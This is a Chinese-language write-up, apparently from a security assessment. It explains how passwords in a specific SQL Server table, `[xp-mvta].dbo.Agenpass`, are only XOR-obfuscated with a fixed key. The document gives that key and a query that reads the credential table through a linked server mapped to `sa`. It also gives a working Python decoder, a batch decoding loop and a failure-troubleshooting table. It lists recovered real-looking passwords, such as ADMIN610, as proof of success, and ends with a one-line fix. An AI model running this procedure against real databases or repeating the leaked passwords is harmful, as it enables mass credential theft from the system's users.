# xp-mvta.dbo.Agenpass —— 静态 8 字节 XOR 口令混淆还原

## 结论
表 `[xp-mvta].dbo.Agenpass` 的口令列 `passwd` 为 `nchar(10)`，未做真正加密：

- 前 8 个字符：逐字节 XOR 固定密钥 `"!@#$%^&*"`
- key = `0x21,0x40,0x23,0x24,0x25,0x5E,0x26,0x2A`
- 第 9/10 字符：明文空格（`0x20 0x20`）

因此任何能读该表的人都可以离线批量还原明文口令，持有该表读权限 == 持有全部明文历史口令。

## 取数（只读）
```sql
-- 例子：经链接服务器 SMAIL（远端映射 sa）透传到 [xp-mvta]
SELECT TOP 50 codigo, fecha_, hora__, passwd
FROM OPENQUERY(SMAIL,
  'SELECT codigo,fecha_,hora__,passwd FROM [xp-mvta].dbo.Agenpass');
```
返回形态（示例行）：
```
ROW: 5|...|0x6C000100770061006A001B0011001B0020002000
```
判据：`passwd` 每行 = 20 字节（0x + 40 hex）= `nchar(10)` 的 UTF-16LE；末 4 hex 恒为 `2000 2000`。

## 解码脚本
```python
import struct

KEY = b"!@#$%^&*"          # 0x21 0x40 0x23 0x24 0x25 0x5E 0x26 0x2A

def decode_nchar10(hexstr: str) -> str:
    """hexstr 形如 '0x6C000100770061006A001B0011001B0020002000'"""
    raw = bytes.fromhex(hexstr[2:] if hexstr.lower().startswith('0x') else hexstr)
    if len(raw) != 20:
        raise ValueError(f"不是 nchar(10) 的 20 字节形态，实际 {len(raw)} 字节")
    u = struct.unpack('<10H', raw)          # 10 个 UTF-16LE 码元
    head = ''.join(chr(c ^ KEY[i]) for i, c in enumerate(u[:8]))
    tail = ''.join(chr(c) for c in u[8:])   # 通常为 '  ' 空格填充
    return head + tail

if __name__ == '__main__':
    sample = "0x6C000100770061006A001B0011001B0020002000"
    print(repr(decode_nchar10(sample)))
```

批量：
```python
# rows = [(codigo, hexpasswd), ...]  从 TOP N / 分批导出
for codigo, h in rows:
    try:
        print(codigo, decode_nchar10(h).rstrip())
    except Exception as e:
        print(codigo, 'ERR', e)
```

## 判据（怎么算成功）
- 解码结果可读：字母/数字为主，同前缀 + 连续编号（如 `JUAMPI00`..`JUAMPI13`、`ALBERTO1`..`9`），
  另有 `51GLORIA` / `NAVIDAD9` / `ADMIN610` / `AGENDA09` 这类典型口令。
- 全量一致性：对 1,007 行只读样本做统一解码，成功率 100%，无乱码 —— 即静态算法成立，
  不存在按行不同的 salt/IV。
- 全程零在线口令尝试，纯离线还原。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 对象名无效 / 登录失败 | 链接服务器未配置、远端映射无权限，与本算法无关 |
| 解出乱码 | 目标列不是 `nchar(10)`，或属于另一套口令表/密钥；回到应用源码、存储过程里找常量 |
| 长度不是 20 字节 | 列被改成 varchar 或已换成真正加密/哈希，不要套用 |
| 末两位不是空格 | 口令占满 10 字符或有别的填充规则，先取全量看分布再定 |
| T-SQL 报语法错 | SQL Server 2000 支持的语法有限，OPENQUERY 里只写简单 SELECT 列名 |

## 修复建议
对该列做真正的单向哈希（加盐），并立即更换其覆盖的全部口令；同时收紧该库/该表的读权限。